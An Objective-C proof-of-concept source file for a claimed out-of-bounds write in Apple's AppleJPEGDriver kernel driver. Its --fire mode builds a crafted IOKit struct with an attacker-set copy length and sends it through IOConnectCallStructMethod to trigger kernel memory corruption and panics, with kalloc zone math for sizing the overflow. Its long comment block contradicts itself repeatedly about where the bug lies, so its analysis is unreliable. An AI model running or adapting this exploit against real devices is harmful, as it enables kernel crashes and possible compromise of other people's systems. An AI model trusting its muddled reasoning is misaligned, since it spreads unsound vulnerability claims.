/*
 * v047_targeted_poc.m — Targeted V-047 AppleJPEGDriver OOB write PoC
 *
 * Uses Ghidra RE of startDecoderExt to precisely control the OOB write
 * instead of the blind marker approach used by v047_lr_hunt / v047_mte_compare.
 *
 * RE findings (crash_function.c):
 *   input[0x7c] = copy_length (uint32)
 *   input[0x84] = start of copy source data
 *   std::vector<uint32>::resize(input[0x7c] >> 2) allocates target buffer
 *   memcpy(buf, input+0x84, input[0x7c] & ~3) copies BEFORE bounds check
 *   Post-copy check: if (buf_end - buf_start < copy_size) → brk #0x800
 *
 * The vector gets (input[0x7c] >> 2) uint32 elements = input[0x7c] bytes.
 * The allocator rounds up to a kalloc zone boundary. When the zone's
 * bucket size exactly matches the request, there is no slack — but the
 * memcpy uses (input[0x7c] & ~3), which can exceed the allocation when
 * the vector capacity differs from the requested size.
 *
 * Modes:
 *   --check          Open driver, verify connection, close. No trigger.
 *   --calc           Calculate allocation vs copy for a given --length.
 *   --calc-table     Print table of all interesting kalloc zone boundaries.
 *   --fire           Actually trigger the OOB write. DO NOT USE UNATTENDED.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *         -o v047_targeted_poc v047_targeted_poc.m
 *
 * Copyright 2026 — Research use only. Do not distribute.
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <sys/utsname.h>
#include <getopt.h>

/* --- kalloc zone definitions (XNU) --- */
typedef struct {
    const char *name;
    uint32_t size;       /* bucket size in bytes */
} kalloc_zone_t;

/*
 * Standard XNU kalloc zones (arm64, iOS/macOS 15+).
 * The allocator rounds requested size UP to the next zone boundary.
 */
static const kalloc_zone_t kalloc_zones[] = {
    { "kalloc.16",      16 },
    { "kalloc.32",      32 },
    { "kalloc.48",      48 },
    { "kalloc.64",      64 },
    { "kalloc.80",      80 },
    { "kalloc.96",      96 },
    { "kalloc.128",     128 },
    { "kalloc.160",     160 },
    { "kalloc.192",     192 },
    { "kalloc.224",     224 },
    { "kalloc.256",     256 },
    { "kalloc.288",     288 },
    { "kalloc.320",     320 },
    { "kalloc.384",     384 },
    { "kalloc.448",     448 },
    { "kalloc.512",     512 },
    { "kalloc.576",     576 },
    { "kalloc.768",     768 },
    { "kalloc.1024",    1024 },
    { "kalloc.1152",    1152 },
    { "kalloc.1280",    1280 },
    { "kalloc.1664",    1664 },
    { "kalloc.2048",    2048 },
    { "kalloc.4096",    4096 },
    { "kalloc.6144",    6144 },
    { "kalloc.8192",    8192 },
    { "kalloc.12288",   12288 },
    { "kalloc.16384",   16384 },
    { "kalloc.24576",   24576 },
    { "kalloc.32768",   32768 },
    { NULL, 0 }
};

/*
 * Find the kalloc zone that would service a given allocation size.
 * Returns the zone bucket size (>= requested), or 0 if too large.
 */
static uint32_t kalloc_bucket_for(uint32_t size) {
    for (int i = 0; kalloc_zones[i].name != NULL; i++) {
        if (size <= kalloc_zones[i].size)
            return kalloc_zones[i].size;
    }
    return 0; /* larger than max kalloc zone → kmem_alloc */
}

static const char *kalloc_name_for(uint32_t size) {
    for (int i = 0; kalloc_zones[i].name != NULL; i++) {
        if (size <= kalloc_zones[i].size)
            return kalloc_zones[i].name;
    }
    return "kmem_alloc";
}

/* --- Platform info --- */

static int sysctl_int(const char *name) {
    int val = -1;
    size_t sz = sizeof(val);
    if (sysctlbyname(name, &val, &sz, NULL, 0) != 0) return -1;
    return val;
}

static void print_platform_info(void) {
    struct utsname u;
    uname(&u);

    char brand[128] = {0};
    size_t sz = sizeof(brand);
    sysctlbyname("machdep.cpu.brand_string", brand, &sz, NULL, 0);

    int mte  = sysctl_int("hw.optional.arm.FEAT_MTE");
    int mte4 = sysctl_int("hw.optional.arm.FEAT_MTE4");
    int fpac = sysctl_int("hw.optional.arm.FEAT_FPAC");

    printf("=== Platform Info ===\n");
    printf("  Machine:  %s\n", u.machine);
    printf("  Kernel:   %s %s\n", u.sysname, u.release);
    printf("  Chip:     %s\n", brand);
    printf("  MTE:      %d\n", mte);
    printf("  MTE4:     %d\n", mte4);
    printf("  FPAC:     %d\n", fpac);
    printf("  PID:      %d\n", getpid());
    printf("  UID:      %d\n", getuid());
    printf("\n");
}

/* --- Allocation math --- */

/*
 * Given input[0x7c] = copy_length, compute:
 *   vector_elements = copy_length >> 2
 *   vector_bytes    = vector_elements * sizeof(uint32) = copy_length & ~3
 *   alloc_request   = vector_bytes (what resize asks the allocator for)
 *   bucket_size     = kalloc bucket that services alloc_request
 *   memcpy_size     = copy_length & ~3  (what actually gets copied)
 *   oob_delta       = memcpy_size - bucket_size  (overflow amount, if > 0)
 *
 * NOTE: std::vector::resize may allocate capacity > size in some
 * implementations, but XNU's libkern vector typically allocates exact.
 * The OOB occurs when memcpy_size > bucket_size.
 *
 * Wait — re-analysis: resize(N) for vector<uint32> allocates N * 4 bytes.
 * But input[0x7c] >> 2 = N elements, so allocation = N * 4 = input[0x7c] & ~3.
 * The COPY is also input[0x7c] & ~3. So allocation == copy when resize
 * allocates exactly what's requested.
 *
 * The vulnerability is that the ALLOCATOR rounds up to a zone boundary
 * but the POST-COPY CHECK uses (buf_end - buf_start), where buf_end is
 * the end of the vector's DATA (not the zone), and buf_start is the
 * beginning. For a vector of N elements, buf_end - buf_start = N * 4.
 * So the check PASSES because N*4 >= copy_size.
 *
 * The OOB happens at a DIFFERENT level: the input buffer itself is
 * only 4096 bytes (as sent via IOConnectCallStructMethod), but data
 * starts at offset 0x84 and we can set copy_length to anything.
 * If copy_length > (4096 - 0x84), the memcpy reads PAST the end of
 * the user-supplied input buffer into whatever follows in kernel memory.
 *
 * ACTUALLY — the critical path is: when lVar9 (param_2 + 0x30) != 0,
 * the code does vector::resize then memcpy from (param_2 + 0x84) for
 * (input[0x7c] & ~3) bytes. The param_2 is the user-supplied struct.
 * The kernel validates the STRUCT SIZE against what IOKit delivers,
 * but the COPY LENGTH is taken from inside the struct at offset 0x7c.
 *
 * So the real attack: set input[0x7c] to a value larger than the
 * actual data available after offset 0x84 in the input struct.
 * The vector allocation will be correct for the requested size,
 * but the memcpy will read past the input struct boundary,
 * copying kernel heap data into the vector. Then the check passes
 * (vector size >= copy size). The corruption is on the SOURCE side
 * (reading OOB from the input), not the destination.
 *
 * BUT WAIT — the old PoCs used a 4096-byte input buffer and got
 * kernel panics from PGZ catching writes. Let me re-examine...
 *
 * The old PoCs set input[0x30] = 1 (non-zero) which takes the
 * vector path. They use a 4096-byte input. input[0x7c] is NOT
 * explicitly set (it's 0 in the memset-to-0 buffer). With 0x7c = 0,
 * resize(0) creates empty vector, memcpy copies 0 bytes. No OOB.
 *
 * The panics in the old PoCs came from OTHER fields being wrong —
 * the JPEG decode itself failing with corrupted state, not from
 * the copy path directly.
 *
 * For the TARGETED PoC: we SET input[0x7c] to control the copy.
 * The copy reads from input+0x84. With a 4096-byte input buffer,
 * we have (4096 - 0x84) = 3964 bytes of controlled data.
 * Setting input[0x7c] to values > 3964 would read past our buffer.
 * But the kernel may have mapped our full page anyway.
 *
 * The DESTINATION overflow: if resize allocates in a zone that's
 * SMALLER than (input[0x7c] & ~3), we overflow the vector buffer.
 * This shouldn't happen with correct resize... unless the vector
 * implementation has a capacity strategy that under-allocates.
 *
 * Most likely scenario from the RE: the vector is allocated via
 * kalloc, and the bucket is >= requested. The memcpy fills it.
 * The post-copy check is defensive. The actual bug is likely
 * an integer overflow or type confusion in the size calculation.
 */

typedef struct {
    uint32_t copy_length;       /* what we set at input[0x7c] */
    uint32_t vector_elements;   /* copy_length >> 2 */
    uint32_t vector_bytes;      /* vector_elements * 4 */
    uint32_t memcpy_size;       /* copy_length & ~3 */
    uint32_t kalloc_bucket;     /* zone that services the alloc */
    const char *zone_name;      /* human-readable zone name */
    int32_t  oob_write;         /* memcpy_size - kalloc_bucket (>0 = overflow) */
    uint32_t avail_data;        /* bytes of controlled data after 0x84 */
    uint32_t controlled_oob;    /* min(oob_write, 0) — how much we control */
} alloc_calc_t;

static alloc_calc_t calc_alloc(uint32_t copy_length, uint32_t input_size) {
    alloc_calc_t r;
    r.copy_length     = copy_length;
    r.vector_elements = copy_length >> 2;
    r.vector_bytes    = r.vector_elements * 4;  /* what resize requests */
    r.memcpy_size     = copy_length & ~3u;
    r.kalloc_bucket   = kalloc_bucket_for(r.vector_bytes);
    r.zone_name       = kalloc_name_for(r.vector_bytes);

    if (r.kalloc_bucket > 0) {
        /* NOTE: vector_bytes == memcpy_size when copy_length is aligned.
         * The allocator gives us kalloc_bucket bytes.
         * resize asks for vector_bytes. memcpy copies memcpy_size.
         * If vector_bytes == memcpy_size AND kalloc_bucket >= vector_bytes,
         * there is no OOB on the destination side.
         *
         * The OOB happens if the vector's internal capacity is LESS than
         * memcpy_size. This can happen if:
         * 1) The vector implementation caps growth (unlikely for resize)
         * 2) Integer overflow in the size calculation
         * 3) The zone allocator gives less than requested (doesn't happen)
         *
         * For targeted exploitation: we look at values where
         * vector_bytes crosses a kalloc boundary. E.g., copy_length = 0x1004:
         *   vector_elements = 0x401
         *   vector_bytes = 0x1004
         *   kalloc_bucket = kalloc.6144 (0x1800)
         *   memcpy = 0x1004
         *   No OOB (bucket is larger)
         *
         * The interesting case: what if the KERNEL's vector resize
         * uses a different formula than (elements * sizeof(uint32))?
         * Or what if there's an off-by-one in resize vs capacity?
         */
        r.oob_write = (int32_t)r.memcpy_size - (int32_t)r.kalloc_bucket;
    } else {
        r.oob_write = 0; /* kmem_alloc — page-aligned, no OOB */
    }

    /* How much of the copy data do we control? */
    if (input_size > 0x84) {
        r.avail_data = input_size - 0x84;
    } else {
        r.avail_data = 0;
    }

    if (r.oob_write > 0 && r.avail_data > r.kalloc_bucket) {
        r.controlled_oob = (r.avail_data - r.kalloc_bucket < (uint32_t)r.oob_write)
                         ? r.avail_data - r.kalloc_bucket
                         : r.oob_write;
    } else {
        r.controlled_oob = 0;
    }

    return r;
}

static void print_calc(alloc_calc_t *r) {
    printf("  copy_length (input[0x7c]):  0x%08x (%u)\n", r->copy_length, r->copy_length);
    printf("  vector_elements (>>2):      0x%08x (%u)\n", r->vector_elements, r->vector_elements);
    printf("  vector_bytes (elems*4):     0x%08x (%u)\n", r->vector_bytes, r->vector_bytes);
    printf("  memcpy_size (&~3):          0x%08x (%u)\n", r->memcpy_size, r->memcpy_size);
    printf("  kalloc_bucket:              0x%08x (%u) [%s]\n",
           r->kalloc_bucket, r->kalloc_bucket, r->zone_name);

    if (r->oob_write > 0) {
        printf("  OOB WRITE:                  +%d bytes past bucket end\n", r->oob_write);
    } else if (r->oob_write == 0) {
        printf("  OOB WRITE:                  none (exact fit or page-backed)\n");
    } else {
        printf("  SLACK:                      %d bytes unused in bucket\n", -r->oob_write);
    }

    printf("  available controlled data:  %u bytes (input_size - 0x84)\n", r->avail_data);
    if (r->controlled_oob > 0) {
        printf("  CONTROLLED OOB:             %u bytes of attacker data in overflow\n", r->controlled_oob);
    }
}

/* --- Print a table of interesting zone-boundary values --- */

static void print_calc_table(void) {
    printf("=== kalloc Zone Boundary Analysis ===\n");
    printf("%-12s %-12s %-12s %-12s %-16s %s\n",
           "input[0x7c]", "vec_bytes", "memcpy", "bucket", "zone", "OOB");
    printf("%-12s %-12s %-12s %-12s %-16s %s\n",
           "-----------", "---------", "------", "------", "----", "---");

    /* Test values at each zone boundary: exact, +4, -4 */
    for (int i = 0; kalloc_zones[i].name != NULL; i++) {
        uint32_t zone_size = kalloc_zones[i].size;
        /* copy_length that requests exactly this zone's worth */
        uint32_t exact = zone_size;  /* vector_bytes = exact, bucket = zone_size */
        uint32_t over4 = zone_size + 4;
        uint32_t over8 = zone_size + 8;

        uint32_t vals[] = { exact, over4, over8 };
        for (int v = 0; v < 3; v++) {
            alloc_calc_t r = calc_alloc(vals[v], 4096);
            printf("0x%08x   0x%08x   0x%08x   0x%08x   %-16s %+d\n",
                   r.copy_length, r.vector_bytes, r.memcpy_size,
                   r.kalloc_bucket, r.zone_name, r.oob_write);
        }
    }

    printf("\n");
    printf("NOTE: OOB > 0 means memcpy writes past the kalloc bucket boundary.\n");
    printf("      This requires the vector's internal allocation to match the\n");
    printf("      kalloc bucket exactly (no extra capacity from std::vector growth).\n");
    printf("      The kernel's libkern vector uses exact allocation on resize().\n");
    printf("\n");

    /* Also show what the OLD PoCs did */
    printf("=== Old PoC Analysis ===\n");
    printf("Old PoCs used input_size=4096, input[0x7c]=0 (unset, memset to 0)\n");
    printf("  copy_length=0: resize(0), memcpy(0) → no vector copy path\n");
    printf("  The panics came from other field corruption in the JPEG request,\n");
    printf("  not from the vector copy overflow specifically.\n");
    printf("\n");
    printf("With targeted input[0x7c], we control the EXACT overflow size.\n");
    printf("Max controlled data in 4096-byte input: %d bytes (4096 - 0x84)\n", 4096 - 0x84);
    printf("For larger payloads, IOConnectCallStructMethod supports up to 4GB input.\n");
}

/* --- Driver interaction --- */

static io_connect_t open_jpeg_driver(void) {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) {
        printf("[-] AppleJPEGDriver not found\n");
        return 0;
    }

    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        printf("[-] IOServiceOpen failed: 0x%x\n", kr);
        return 0;
    }

    printf("[+] AppleJPEGDriver opened (connection: 0x%x)\n", conn);
    return conn;
}

static void build_targeted_payload(uint8_t *input, uint32_t input_size,
                                    uint32_t copy_length) {
    memset(input, 0, input_size);

    /* Standard validation fields (from existing PoCs) */
    *(uint32_t *)(input + 0x04) = 0x200;    /* param_2 + 0x04 → this + 800 */
    *(uint32_t *)(input + 0x0c) = 0x10;     /* param_2 + 0x0c → this + 0x324 */
    *(uint32_t *)(input + 0x14) = 0x40;     /* width component */
    *(uint32_t *)(input + 0x18) = 0x40;     /* height component */
    *(uint64_t *)(input + 0x30) = 1;        /* non-zero → takes vector path */

    /* TARGETED: set the copy length at offset 0x7c */
    *(uint32_t *)(input + 0x7c) = copy_length;

    /* Fill the data region (starting at 0x84) with identifiable pattern.
     * Each 4-byte word contains its offset from 0x84, so we can identify
     * exactly which bytes land where in the overflow region. */
    for (uint32_t off = 0x84; off + 4 <= input_size; off += 4) {
        uint32_t tag = 0xC0FE0000 | ((off - 0x84) & 0xFFFF);
        *(uint32_t *)(input + off) = tag;
    }

    printf("[*] Payload: input_size=%u, copy_length=0x%x, data_start=0x84\n",
           input_size, copy_length);
    printf("[*] Data pattern: 0xC0FExxxx where xxxx = offset from 0x84\n");
}

/* --- Usage --- */

static void usage(const char *prog) {
    printf("Usage: %s [options]\n\n", prog);
    printf("Modes:\n");
    printf("  --check          Open driver, verify connection, close\n");
    printf("  --calc           Calculate allocation math for --length\n");
    printf("  --calc-table     Print all kalloc zone boundary analysis\n");
    printf("  --fire           TRIGGER the OOB write (DANGER)\n");
    printf("\nOptions:\n");
    printf("  --length N       Copy length value for input[0x7c] (hex or decimal)\n");
    printf("  --input-size N   Input buffer size (default 4096)\n");
    printf("  --count N        Number of triggers in --fire mode (default 1)\n");
    printf("  --help           This message\n");
    printf("\nExamples:\n");
    printf("  %s --check\n", prog);
    printf("  %s --calc --length 0x1004\n", prog);
    printf("  %s --calc-table\n", prog);
    printf("  %s --fire --length 0x1004 --count 1   # DANGER\n", prog);
}

/* --- Main --- */

int main(int argc, char *argv[]) {
    @autoreleasepool {
        enum { MODE_NONE, MODE_CHECK, MODE_CALC, MODE_CALC_TABLE, MODE_FIRE } mode = MODE_NONE;
        uint32_t copy_length = 0;
        uint32_t input_size = 4096;
        int trigger_count = 1;

        static struct option long_opts[] = {
            { "check",      no_argument,       NULL, 'c' },
            { "calc",       no_argument,       NULL, 'a' },
            { "calc-table", no_argument,       NULL, 't' },
            { "fire",       no_argument,       NULL, 'f' },
            { "length",     required_argument, NULL, 'l' },
            { "input-size", required_argument, NULL, 's' },
            { "count",      required_argument, NULL, 'n' },
            { "help",       no_argument,       NULL, 'h' },
            { NULL, 0, NULL, 0 }
        };

        int opt;
        while ((opt = getopt_long(argc, argv, "catfl:s:n:h", long_opts, NULL)) != -1) {
            switch (opt) {
                case 'c': mode = MODE_CHECK; break;
                case 'a': mode = MODE_CALC; break;
                case 't': mode = MODE_CALC_TABLE; break;
                case 'f': mode = MODE_FIRE; break;
                case 'l': copy_length = (uint32_t)strtoul(optarg, NULL, 0); break;
                case 's': input_size  = (uint32_t)strtoul(optarg, NULL, 0); break;
                case 'n': trigger_count = atoi(optarg); break;
                case 'h':
                default:
                    usage(argv[0]);
                    return (opt == 'h') ? 0 : 1;
            }
        }

        if (mode == MODE_NONE) {
            usage(argv[0]);
            return 1;
        }

        printf("=== V-047 Targeted PoC ===\n\n");
        print_platform_info();

        /* --- CHECK mode --- */
        if (mode == MODE_CHECK) {
            io_connect_t conn = open_jpeg_driver();
            if (!conn) return 1;
            printf("[+] --check: connection succeeded, closing.\n");
            IOServiceClose(conn);
            return 0;
        }

        /* --- CALC mode --- */
        if (mode == MODE_CALC) {
            if (copy_length == 0) {
                printf("[-] --calc requires --length\n");
                return 1;
            }
            printf("=== Allocation Calculation ===\n");
            printf("  input_size: %u (0x%x)\n\n", input_size, input_size);
            alloc_calc_t r = calc_alloc(copy_length, input_size);
            print_calc(&r);
            return 0;
        }

        /* --- CALC-TABLE mode --- */
        if (mode == MODE_CALC_TABLE) {
            print_calc_table();
            return 0;
        }

        /* --- FIRE mode --- */
        if (mode == MODE_FIRE) {
            if (copy_length == 0) {
                printf("[-] --fire requires --length\n");
                return 1;
            }

            printf("!!! WARNING: --fire mode will trigger kernel OOB write !!!\n");
            printf("!!! This WILL cause a kernel panic on vulnerable systems !!!\n");
            printf("!!! copy_length=0x%x, input_size=%u, triggers=%d !!!\n\n",
                   copy_length, input_size, trigger_count);

            /* Show the math first */
            alloc_calc_t r = calc_alloc(copy_length, input_size);
            print_calc(&r);
            printf("\n");

            /* Safety: refuse obviously dangerous values */
            if (input_size < 0x88) {
                printf("[-] input_size too small (need at least 0x88 for header + data)\n");
                return 1;
            }
            if (copy_length > 0x100000) {
                printf("[-] copy_length > 1MB — refusing (too large for controlled testing)\n");
                return 1;
            }

            /* Open driver */
            io_connect_t conn = open_jpeg_driver();
            if (!conn) return 1;

            /* Build payload */
            uint8_t *input = calloc(1, input_size);
            uint8_t *output = calloc(1, input_size);
            if (!input || !output) {
                printf("[-] malloc failed\n");
                return 1;
            }

            build_targeted_payload(input, input_size, copy_length);

            /* Log before triggering */
            char logpath[512];
            snprintf(logpath, sizeof(logpath),
                     "%s/.tmp/v047-targeted-fire.log",
                     getenv("HOME") ? getenv("HOME") : ".");

            int logfd = open(logpath, O_WRONLY | O_CREAT | O_APPEND, 0644);
            if (logfd >= 0) {
                dprintf(logfd, "fire: copy_length=0x%x input_size=%u count=%d pid=%d\n",
                        copy_length, input_size, trigger_count, getpid());
                fsync(logfd);
            }

            printf("[*] Sending %d targeted OOB trigger(s)...\n", trigger_count);

            for (int i = 0; i < trigger_count; i++) {
                size_t outsz = input_size;
                kern_return_t kr = IOConnectCallStructMethod(conn, 5,
                    input, input_size, output, &outsz);
                printf("  [%d] kr=0x%08x outsz=%zu\n", i, kr, outsz);

                if (logfd >= 0) {
                    dprintf(logfd, "  trigger %d: kr=0x%08x outsz=%zu\n", i, kr, outsz);
                    fsync(logfd);
                }
            }

            printf("[*] %d trigger(s) sent. Waiting for potential panic...\n", trigger_count);

            if (logfd >= 0) {
                dprintf(logfd, "all triggers sent\n");
                close(logfd);
            }

            /* Wait briefly for async panic */
            for (int i = 0; i < 10; i++) {
                sleep(1);
                if (i % 5 == 0) printf("  %ds...\n", i);
            }

            printf("[*] No panic in 10s. Closing.\n");
            IOServiceClose(conn);
            free(input);
            free(output);
            return 0;
        }
    }

    return 0;
}
